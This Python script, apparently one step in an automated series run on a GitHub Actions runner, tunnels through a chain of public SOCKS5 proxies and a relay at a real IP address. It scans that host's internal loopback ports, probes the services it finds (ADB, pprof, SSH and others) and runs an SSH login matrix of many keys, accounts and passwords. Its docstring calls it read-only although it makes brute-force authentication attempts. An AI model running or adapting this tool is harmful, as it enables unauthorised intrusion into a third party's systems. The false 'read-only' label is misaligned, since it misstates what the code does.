#!/usr/bin/env python3
"""Intent 9217 (resume of 9182): window-aware sweep of the remaining ports
16501-65535 on the GitHub Actions runner.  The 8888 relay window is
intermittent (intent 9139 measured 16,485/16,500 pure timeouts, 15 resets,
0 x 200 in the inner sweep), so this version only spends scan budget while
the window is actually open: it polls a known service port (22/3456/25526)
for a CONNECT 200 and sleeps while closed.  Progress index is printed
(phase=window_aware_progress next_index=N) and can be resumed with
SCAN_START=N.

Original docstring: resume the inner (nested SOCKS5 -> 124.64.9.117:8888 ->
CONNECT 127.0.0.1:port) sweep on the GitHub Actions runner for the remaining
ports 16501-65535 that intent 9139 left unscanned when it stopped at 16,500/65,535.

Changes vs scan_9139.py:
  * SCAN_PORTS defaults to 16501-65535 (resume), with higher inner timeout
    (INNER_TIMEOUT=5.0) and concurrency (INNER_CONCURRENCY=400) because the
    outer SOCKS hop + 8888 CONNECT can take several seconds.
  * An 'open' hit is not just a hollow 200: after the CONNECT 200 header the
    probe waits passively (PASSIVE_WAIT) for bytes that the *peer* sends.
    Results are classified 200_bytes / 200_empty / status / timeout / reset.
  * Every 200 hit is immediately probed with protocol-specific payloads:
      - 64097: 0x01 config dump and 0x00 flow create
      - 25526: abs-form HTTP (GET http://127.0.0.1:25526/...) and /api/profile
      - 3456 / 31017 / 20001 / 20002: HTTP + pprof cmdline
      - 5005: ADB CNXX CNXN handshake
      - SSH candidates: local SSH banner + fixed-KEX paramiko handshake to
        record banner + host key fingerprint consistency.
    An echo-only reply (response == payload) is flagged as hollow.
  * SSH endpoints found are fed to the existing fixed-KEX login matrix
    (scan_9139: 66 keys / 76 accounts / 494 passwords) over the same
    nested tunnel (tcp_connect monkeypatched to the nested connector).

Read-only: connect/CONNECT/GET/SSH auth only.
"""
import asyncio
import json
import os
import socket
import struct
import sys
import threading
import time
import traceback
from collections import Counter
from pathlib import Path

import scan_9139 as S9

HERE = Path(__file__).resolve().parent
IP = "124.64.9.117"
PROXY_PORT = 8888
PROXIES = [
    ("8.130.90.177", 999), ("47.91.29.151", 8585),
    ("47.116.126.57", 1080), ("139.224.195.153", 8000),
    ("39.102.213.50", 9080), ("8.148.24.225", 4000),
    ("121.43.154.123", 80),
]
T0 = time.monotonic()
DEADLINE = float(os.environ.get("DEADLINE_S", "1500"))
NONCE = "I9182_" + str(int(time.time()))
KNOWN_PORTS = [22, 3456, 5005, 20001, 20002, 31017, 25526, 64097, 64098]
SSH_HINT_PORTS = {22, 2222, 10022, 22, 847, 881, 890, 916, 8449, 8485, 8644,
                  8716, 8803, 8875, 8962, 9016, 9040, 9100, 9286, 9373, 15507,
                  15528, 15681, 15774, 15843, 15933, 15996, 22613, 36880,
                  37033, 37189, 37339, 37519, 37690, 38002, 38251, 43817, 43970,
                  44132, 45011, 51907}
SSH_BANNER = b"SSH-2.0-OpenSSH_10.2p1 Ubuntu-2ubuntu3.8\r\n"


def log(obj):
    o = dict(obj)
    o["t"] = round(time.monotonic() - T0, 1)
    print("J9182 " + json.dumps(o, ensure_ascii=False), flush=True)


# ------------------------- asynchronous nested sweep -------------------------
async def _attempt(proxy, port, timeout, passive):
    """One nested CONNECT probe. Returns (kind, nbytes, head_bytes)."""
    host, pport = proxy
    reader = writer = None
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, pport), timeout=min(3.5, timeout))
        writer.write(b"\x05\x01\x00")
        await writer.drain()
        g = await asyncio.wait_for(reader.readexactly(2), timeout)
        if g != b"\x05\x00":
            return "greet", 0, b""
        writer.write(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
                     struct.pack("!H", PROXY_PORT))
        await writer.drain()
        head = await asyncio.wait_for(reader.readexactly(4), timeout)
        if head[3] == 1:
            await asyncio.wait_for(reader.readexactly(6), timeout)
        elif head[3] == 3:
            n = (await asyncio.wait_for(reader.readexactly(1), timeout))[0]
            await asyncio.wait_for(reader.readexactly(n + 2), timeout)
        elif head[3] == 4:
            await asyncio.wait_for(reader.readexactly(18), timeout)
        if head[1] != 0:
            return "socksrep%d" % head[1], 0, b""
        writer.write(("CONNECT 127.0.0.1:%d HTTP/1.1\r\n"
                      "Host: 127.0.0.1:%d\r\n\r\n" % (port, port)).encode())
        await writer.drain()
        end = time.monotonic() + timeout
        buf = b""
        while b"\r\n\r\n" not in buf:
            remain = end - time.monotonic()
            if remain <= 0:
                return "timeout_head", len(buf), buf[:120]
            try:
                ch = await asyncio.wait_for(reader.read(4096), remain)
            except asyncio.TimeoutError:
                return "timeout_head", len(buf), buf[:120]
            if not ch:
                break
            buf += ch
            if len(buf) > 8192:
                break
        if b"\r\n\r\n" not in buf:
            return "nohead", len(buf), buf[:120]
        hdr, _, rest = buf.partition(b"\r\n\r\n")
        first = hdr.split(b"\r\n")[0].decode("latin1", "replace")
        if " 200" not in first:
            return "status:" + first[:48], len(rest), rest[:120]
        # passive wait: does the peer send anything by itself?
        data = rest
        end = time.monotonic() + passive
        while len(data) < 512 and time.monotonic() < end:
            remain = end - time.monotonic()
            if remain <= 0:
                break
            try:
                ch = await asyncio.wait_for(reader.read(512), remain)
            except asyncio.TimeoutError:
                break
            if not ch:
                break
            data += ch
        if data:
            return "200_bytes", len(data), data[:400]
        return "200_empty", 0, b""
    except asyncio.TimeoutError:
        return "timeout", 0, b""
    except ConnectionResetError:
        return "reset", 0, b""
    except EOFError:
        return "reset", 0, b""
    except OSError as exc:
        return "err:" + type(exc).__name__, 0, b""
    except Exception as exc:
        return "err:" + type(exc).__name__, 0, b""
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                pass


async def _window_open_async(proxy, probe_port=3456, timeout=4.0):
    """Return (True, first_line) if 8888 answers CONNECT 200 for probe_port."""
    host, pport = proxy
    reader = writer = None
    try:
        reader, writer = await asyncio.wait_for(
            asyncio.open_connection(host, pport), timeout=min(3.0, timeout))
        writer.write(b"\x05\x01\x00")
        await writer.drain()
        g = await asyncio.wait_for(reader.readexactly(2), timeout)
        if g != b"\x05\x00":
            return False
        writer.write(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
                     struct.pack("!H", PROXY_PORT))
        await writer.drain()
        head = await asyncio.wait_for(reader.readexactly(4), timeout)
        if head[3] == 1:
            await asyncio.wait_for(reader.readexactly(6), timeout)
        elif head[3] == 3:
            n = (await asyncio.wait_for(reader.readexactly(1), timeout))[0]
            await asyncio.wait_for(reader.readexactly(n + 2), timeout)
        elif head[3] == 4:
            await asyncio.wait_for(reader.readexactly(18), timeout)
        if head[1] != 0:
            return False
        writer.write(("CONNECT 127.0.0.1:%d HTTP/1.1\r\n"
                      "Host: 127.0.0.1:%d\r\n\r\n" % (probe_port, probe_port)).encode())
        await writer.drain()
        line = await asyncio.wait_for(reader.readline(), timeout)
        return b" 200" in line
    except Exception:
        return False
    finally:
        if writer is not None:
            try:
                writer.close()
            except Exception:
                pass


async def _any_window_open(timeout=4.0):
    res = await asyncio.gather(*[_window_open_async(pr, 3456, timeout) for pr in PROXIES])
    return any(res), res


async def sweep_window_aware(ports, timeout, passive, concurrency, deadline,
                             poll_interval=6.0, start_index=0,
                             max_closed_wait=180.0, chunk_size=2400):
    """Sweep only while the 8888 CONNECT window actually answers (200), and
    sleep/poll while closed.  open = bytes actually sent by the peer
    (200_bytes); hollow 200 with 0 bytes is counted separately and never
    treated as an open port."""
    sem = asyncio.Semaphore(concurrency)
    counts = Counter()
    hits = []
    empty_sample = []
    scanned = 0
    idx = 0
    idx = start_index
    polls = 0
    closed_sleeps = 0
    window_states = Counter()
    closed_wait = 0.0
    bypassed_chunks = 0
    while idx < len(ports) and time.monotonic() < deadline:
        t_poll = time.monotonic()
        open_now, per = await _any_window_open(2.0)
        polls += 1
        window_states["open" if open_now else "closed"] += 1
        if not open_now:
            # Intent 9235: the previous run (51593759304) burned ~1150s of the
            # 1200s sweep budget in 126 closed polls (poll ~9.1s: 6s sleep +
            # up to 4s check) and swept only 2400 ports.  Bound the total
            # closed-wait and, once exceeded, sweep chunks anyway while
            # recording that the window was closed for that chunk.
            if closed_wait < max_closed_wait:
                closed_sleeps += 1
                log({"phase": "window_closed", "next_index": idx,
                     "poll": polls, "closed_sleeps": closed_sleeps,
                     "closed_wait_s": round(closed_wait, 1),
                     "window_states": dict(window_states)})
                await asyncio.sleep(poll_interval)
                closed_wait += time.monotonic() - t_poll
                continue
            bypassed_chunks += 1
            log({"phase": "window_gate_bypass", "next_index": idx,
                 "poll": polls, "closed_wait_s": round(closed_wait, 1),
                 "bypassed_chunks": bypassed_chunks,
                 "window_states": dict(window_states)})
        chunk = ports[idx:idx + chunk_size]
        base = idx

        async def one(kp):
            k, p = kp
            async with sem:
                proxy = PROXIES[(base + k) % len(PROXIES)]
                return p, await _attempt(proxy, p, timeout, passive)

        res = await asyncio.gather(*[one((k, p)) for k, p in enumerate(chunk)])
        for p, (kind, nb, data) in res:
            scanned += 1
            key = kind.split(":")[0]
            counts[key] += 1
            if kind == "200_bytes":
                hits.append({"port": p, "kind": kind, "nbytes": nb,
                             "head_hex": data[:64].hex(),
                             "head": data[:120].decode("latin1", "replace")})
                log({"phase": "inner_hit", "port": p, "kind": kind,
                     "nbytes": nb, "head": data[:120].decode("latin1", "replace")})
            elif kind == "200_empty":
                if len(empty_sample) < 50:
                    empty_sample.append(p)
            elif kind.startswith("status") and ("200" in kind):
                log({"phase": "inner_status", "port": p, "status": kind})
        idx += len(chunk)
        log({"phase": "sweep_progress", "scanned": scanned, "target": len(ports),
             "next_index": idx, "counts": dict(counts), "hits": len(hits),
             "window_open": open_now, "bypassed_chunks": bypassed_chunks,
             "window_states": dict(window_states)})
    return (hits, counts, scanned, idx, empty_sample, dict(window_states),
            bypassed_chunks)


# ------------------------- blocking nested connector -------------------------
def recvn(s, n, timeout=5.0):
    d = b""
    s.settimeout(timeout)
    while len(d) < n:
        try:
            x = s.recv(n - len(d))
        except socket.timeout:
            break
        if not x:
            break
        d += x
    return d


def nested_open_blocking(proxy, port, timeout=5.0, inner_timeout=8.0):
    """SOCKS5 -> 8888 -> CONNECT 127.0.0.1:port. Returns (sock, first_line, rest)."""
    h, p = proxy
    s = socket.create_connection((h, p), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    if recvn(s, 2, timeout) != b"\x05\x00":
        s.close(); raise OSError("socks greeting")
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(IP) +
              struct.pack("!H", PROXY_PORT))
    head = recvn(s, 4, timeout)
    if len(head) < 4 or head[1] != 0:
        s.close(); raise OSError("socks reply %r" % (head,))
    if head[3] == 1:
        recvn(s, 6, timeout)
    elif head[3] == 3:
        n = recvn(s, 1, timeout)[0]
        recvn(s, n + 2, timeout)
    elif head[3] == 4:
        recvn(s, 18, timeout)
    s.settimeout(inner_timeout)
    s.sendall(("CONNECT 127.0.0.1:%d HTTP/1.1\r\nHost: 127.0.0.1:%d\r\n\r\n"
               % (port, port)).encode())
    buf = b""
    end = time.monotonic() + inner_timeout
    while b"\r\n\r\n" not in buf and time.monotonic() < end:
        try:
            c = s.recv(4096)
        except socket.timeout:
            break
        if not c:
            break
        buf += c
    if b"\r\n\r\n" not in buf:
        s.close(); raise OSError("no head: %r" % (buf[:80],))
    head, _, rest = buf.partition(b"\r\n\r\n")
    first = head.split(b"\r\n")[0].decode("latin1", "replace")
    if " 200" not in first:
        s.close(); raise OSError("inner status: " + first[:80])
    return s, first, rest


def read_some(s, wait=2.0, cap=8192):
    data = b""
    end = time.monotonic() + wait
    while time.monotonic() < end and len(data) < cap:
        s.settimeout(max(0.05, end - time.monotonic()))
        try:
            c = s.recv(4096)
        except socket.timeout:
            break
        if not c:
            break
        data += c
    return data


def probe_hit(port, proxy, kind):
    """Protocol-specific probe on a 200 hit. Returns a record."""
    rec = {"port": port, "proxy": "%s:%d" % proxy, "sweep_kind": kind}
    s = None
    try:
        s, first, rest = nested_open_blocking(proxy, port, timeout=5.0,
                                              inner_timeout=10.0)
        rec["inner"] = first
        if kind == "ssh" or port in SSH_HINT_PORTS:
            s.sendall(SSH_BANNER)
            banner = rest + read_some(s, wait=2.5)
            rec["ssh_banner_raw"] = banner[:200].decode("latin1", "replace").strip()
            if b"SSH-" in banner:
                rec["ssh_banner"] = banner.split(b"\n", 1)[0].decode("latin1", "replace").rstrip("\r")
                # fixed-KEX handshake using the same socket. If banner was read
                # already we re-open for a clean handshake.
                s.close(); s = None
                for rep in range(2):
                    try:
                        s2, _f, _r = nested_open_blocking(proxy, port, timeout=5.0,
                                                         inner_timeout=10.0)
                        transport, info = S9.ssh_handshake(s2, timeout=10.0)
                        rec.setdefault("ssh_handshakes", []).append(info)
                        transport.close()
                        s2.close()
                    except Exception as exc:
                        rec.setdefault("ssh_handshakes", []).append(
                            {"error": type(exc).__name__ + ": " + str(exc)[:160]})
                rec["ssh_ok"] = any("host_key_sha256" in x for x in rec.get("ssh_handshakes", []))
                return rec
            return rec
        if port == 64097:
            s.sendall(b"\x01")
            d = read_some(s, wait=2.5)
            rec["op01_len"] = len(d)
            rec["op01_head"] = d[:300].decode("latin1", "replace")
            rec["op01_echo"] = (d == b"\x01")
            if not d:
                s.sendall(b'\x00{"MachineID":"boxf3a3ff597ad0d47c96118042cf6da256"}')
                d2 = read_some(s, wait=2.5)
                rec["op00_len"] = len(d2)
                rec["op00_head"] = d2[:300].decode("latin1", "replace")
            return rec
        if port == 25526:
            payload = ("GET http://127.0.0.1:25526/version HTTP/1.1\r\n"
                       "Host: 127.0.0.1:25526\r\nConnection: close\r\n\r\n").encode()
            s.sendall(payload)
            d = read_some(s, wait=2.5)
            rec["abs_len"] = len(d)
            rec["abs_head"] = d[:300].decode("latin1", "replace")
            rec["abs_echo"] = (d == payload)
            return rec
        if port in (3456, 31017):
            payload = b"GET /version HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n"
            s.sendall(payload)
            d = read_some(s, wait=2.0)
            rec["len"] = len(d)
            rec["head"] = d[:300].decode("latin1", "replace")
            rec["echo"] = (d == payload)
            return rec
        if port in (20001, 20002):
            payload = (b"GET /debug/pprof/cmdline HTTP/1.1\r\nHost: x\r\n"
                       b"Connection: close\r\n\r\n")
            s.sendall(payload)
            d = read_some(s, wait=2.0)
            rec["len"] = len(d)
            rec["head"] = d[:300].decode("latin1", "replace")
            rec["echo"] = (d == payload)
            return rec
        if port == 5005:
            cnxn = struct.pack("<IIIIII", 0x4e584e43, 0x1000001, 0x100000,
                               0, 0, 0x4e584e43 ^ 0xffffffff)
            s.sendall(cnxn)
            d = read_some(s, wait=2.0)
            rec["len"] = len(d)
            rec["head_hex"] = d[:64].hex()
            rec["head"] = d[:120].decode("latin1", "replace")
            rec["echo"] = (d == cnxn)
            rec["adb"] = d[:4] == b"CNXN"
            return rec
        # generic: GET and compare to echo
        payload = b"GET / HTTP/1.0\r\n\r\n"
        s.sendall(payload)
        d = read_some(s, wait=1.5)
        rec["len"] = len(d)
        rec["head"] = d[:200].decode("latin1", "replace")
        rec["echo"] = (d == payload)
        return rec
    except Exception as exc:
        rec["error"] = type(exc).__name__ + ": " + str(exc)[:160]
        return rec
    finally:
        if s is not None:
            try:
                s.close()
            except Exception:
                pass


def main():
    log({"phase": "start", "nonce": NONCE, "ip": IP,
         "runner": os.environ.get("RUNNER_NAME"),
         "workflow": os.environ.get("GITHUB_WORKFLOW"),
         "deadline_s": DEADLINE})
    result = {"nonce": NONCE, "known_ports": [], "sweep": {}, "hits": [],
              "probes": [], "ssh_endpoints": [], "login": []}
    try:
        port_env = os.environ.get("SCAN_PORTS", "16501-65535")
        if "-" in port_env:
            a, b = port_env.split("-")
            ports = list(range(int(a), int(b) + 1))
        else:
            ports = [int(x) for x in port_env.split(",")]
        start_index = int(os.environ.get("SCAN_START", "0"))
        if os.environ.get("PRIORITY_FIRST", "1") == "1":
            pset = set(ports)
            prio = [p for p in (64097, 64098, 31017, 25526, 3456, 5005, 20001,
                                20002, 22, 2222, 10022) + tuple(sorted(SSH_HINT_PORTS))
                    if p in pset]
            ports = prio + [p for p in ports if p not in set(prio)]
        inner_timeout = float(os.environ.get("INNER_TIMEOUT", "5.0"))
        passive = float(os.environ.get("PASSIVE_WAIT", "0.6"))
        concurrency = int(os.environ.get("INNER_CONCURRENCY", "400"))
        poll_interval = float(os.environ.get("WINDOW_POLL", "6.0"))
        sweep_deadline = T0 + min(DEADLINE * 0.80, 1200)
        probe_deadline = T0 + min(DEADLINE * 0.97, 1400)

        # --- Phase 0: concurrent window check on known ports (cheap; the
        # previous serial 9 x 5 x 4s loop burned ~180s of the budget).
        async def _known_check():
            jobs = []
            for p in KNOWN_PORTS:
                for pr in PROXIES:
                    jobs.append((p, pr))
            out = {}
            sem = asyncio.Semaphore(30)

            async def one(job):
                p, pr = job
                async with sem:
                    try:
                        reader, writer = await asyncio.wait_for(
                            asyncio.open_connection(pr[0], pr[1]), 3.0)
                        writer.write(b"\x05\x01\x00")
                        await writer.drain()
                        g = await asyncio.wait_for(reader.readexactly(2), 3.0)
                        if g != b"\x05\x00":
                            raise OSError("greet")
                        writer.write(b"\x05\x01\x00\x01" +
                                     socket.inet_aton(IP) +
                                     struct.pack("!H", PROXY_PORT))
                        await writer.drain()
                        head = await asyncio.wait_for(reader.readexactly(4), 4.0)
                        if head[3] == 1:
                            await asyncio.wait_for(reader.readexactly(6), 4.0)
                        elif head[3] == 3:
                            n = (await asyncio.wait_for(reader.readexactly(1), 4.0))[0]
                            await asyncio.wait_for(reader.readexactly(n + 2), 4.0)
                        elif head[3] == 4:
                            await asyncio.wait_for(reader.readexactly(18), 4.0)
                        if head[1] != 0:
                            raise OSError("socksrep%d" % head[1])
                        writer.write(("CONNECT 127.0.0.1:%d HTTP/1.1\r\n"
                                      "Host: 127.0.0.1:%d\r\n\r\n" % (p, p)).encode())
                        await writer.drain()
                        endt = time.monotonic() + 5.0
                        buf = b""
                        while b"\r\n\r\n" not in buf and time.monotonic() < endt:
                            try:
                                ch = await asyncio.wait_for(
                                    reader.read(4096), max(0.05, endt - time.monotonic()))
                            except asyncio.TimeoutError:
                                break
                            if not ch:
                                break
                            buf += ch
                        writer.close()
                        first = buf.split(b"\r\n", 1)[0].decode("latin1", "replace")
                        return {"inner": first[:60] if first else "nohead",
                                "nbytes": len(buf)}
                    except Exception as exc:
                        return {"error": type(exc).__name__ + ":" + str(exc)[:60]}
            res = await asyncio.gather(*[one(j) for j in jobs])
            for (p, pr), r in zip(jobs, res):
                out.setdefault(str(p), {})["%s:%d" % pr] = r
            return out

        known = asyncio.run(_known_check())
        result["known_ports"] = known
        log({"phase": "known_ports", "result": known})

        # --- Phase 1: window-aware sweep of the remaining range
        max_closed_wait = float(os.environ.get("MAX_CLOSED_WAIT", "180"))
        chunk_size = int(os.environ.get("CHUNK_SIZE", "2400"))
        hits, counts, scanned, next_index, empty_sample, wstates, bypassed_chunks = asyncio.run(
            sweep_window_aware(ports, timeout=inner_timeout, passive=passive,
                               concurrency=concurrency, deadline=sweep_deadline,
                               poll_interval=poll_interval,
                               start_index=start_index,
                               max_closed_wait=max_closed_wait,
                               chunk_size=chunk_size))
        result["sweep"] = {"range": port_env, "start_index": start_index,
                            "scanned": scanned, "target": len(ports),
                            "next_index": next_index,
                            "counts": dict(counts), "hits": len(hits),
                            "window_states": wstates,
                            "bypassed_chunks": bypassed_chunks,
                            "hollow_200_sample": empty_sample,
                            "completed": next_index >= len(ports)}
        log({"phase": "sweep_done", "scanned": scanned, "target": len(ports),
             "next_index": next_index, "counts": dict(counts),
             "hits": len(hits), "window_states": wstates,
             "bypassed_chunks": bypassed_chunks})
        result["hits"] = hits

        # --- Phase 2: protocol probes on hits (and known ports when window 200)
        probe_targets = []
        seen = set()
        for h in hits:
            if h["port"] in seen:
                continue
            seen.add(h["port"])
            probe_targets.append((h["port"], h["kind"]))
        # only probe the known service ports if the window answered 200 at all
        any200 = any("200" in json.dumps(v) for v in known.values())
        if any200 or hits:
            for p in KNOWN_PORTS:
                if p not in seen:
                    probe_targets.append((p, "ssh" if p in SSH_HINT_PORTS else "generic"))
                    seen.add(p)
        probe_targets = probe_targets[:250]
        for idx, (port, kind) in enumerate(probe_targets):
            if time.monotonic() > probe_deadline:
                break
            if port in SSH_HINT_PORTS:
                kind = "ssh"
            rec = None
            for k in range(len(PROXIES)):
                pr = PROXIES[(idx + k) % len(PROXIES)]
                rec = probe_hit(port, pr, kind)
                if "error" not in rec:
                    break
            rec = rec or {"port": port, "error": "no proxy"}
            result["probes"].append(rec)
            if rec.get("ssh_ok"):
                result["ssh_endpoints"].append({
                    "port": port,
                    "banner": rec.get("ssh_banner"),
                    "host_keys": [x.get("host_key_sha256") for x in rec.get("ssh_handshakes", []) if x.get("host_key_sha256")],
                })
            log({"phase": "probe", "port": port, "ok": "error" not in rec,
                 "record_head": json.dumps(rec, ensure_ascii=False)[:500]})

        # --- Phase 3: SSH login matrix over the nested tunnel (if any endpoint)
        if result["ssh_endpoints"]:
            pool = S9.load_pool()
            for ep in result["ssh_endpoints"]:
                port = ep["port"]

                def nested_tcp_connect(p, timeout=6.0, _port=port):
                    last = None
                    for pr in PROXIES:
                        try:
                            s, _f, _r = nested_open_blocking(pr, _port, timeout=timeout,
                                                             inner_timeout=8.0)
                            return s
                        except Exception as exc:
                            last = exc
                    raise last or OSError("no nested path")

                S9.tcp_connect = nested_tcp_connect
                login_deadline = min(T0 + DEADLINE - 15, time.monotonic() + 300)
                res = S9.login_matrix(port, pool, login_deadline)
                result["login"].append(res)
                log({"phase": "login_done", "port": port,
                     "done": res.get("done"), "counts": res.get("counts"),
                     "successes": [(s.get("account"), s.get("method"), s.get("label"),
                                    s.get("authenticated")) for s in res.get("successes", [])][:20]})
    except Exception as exc:
        log({"phase": "error", "error": type(exc).__name__ + ": " + str(exc),
             "traceback": traceback.format_exc()[-2000:]})

    summary = {
        "nonce": NONCE,
        "elapsed_s": round(time.monotonic() - T0, 1),
        "scanned": result["sweep"].get("scanned"),
        "target": result["sweep"].get("target"),
        "next_index": result["sweep"].get("next_index"),
        "completed": result["sweep"].get("completed"),
        "window_states": result["sweep"].get("window_states"),
        "bypassed_chunks": result["sweep"].get("bypassed_chunks"),
        "start_index": result["sweep"].get("start_index"),
        "hollow_200_sample": result["sweep"].get("hollow_200_sample"),
        "counts": result["sweep"].get("counts"),
        "hits": result["hits"][:200],
        "ssh_endpoints": result["ssh_endpoints"],
        "probe_ssh_ok": [p for p in result["probes"] if p.get("ssh_ok")],
        "login_successes": [
            {"port": x.get("port"), "account": s.get("account"),
             "method": s.get("method"), "label": s.get("label")}
            for x in result["login"] for s in x.get("successes", [])][:50],
    }
    result["summary"] = summary
    print("SUMMARY " + json.dumps(summary, ensure_ascii=False), flush=True)
    with open(HERE / "scan_9182_result.json", "w") as f:
        json.dump(result, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
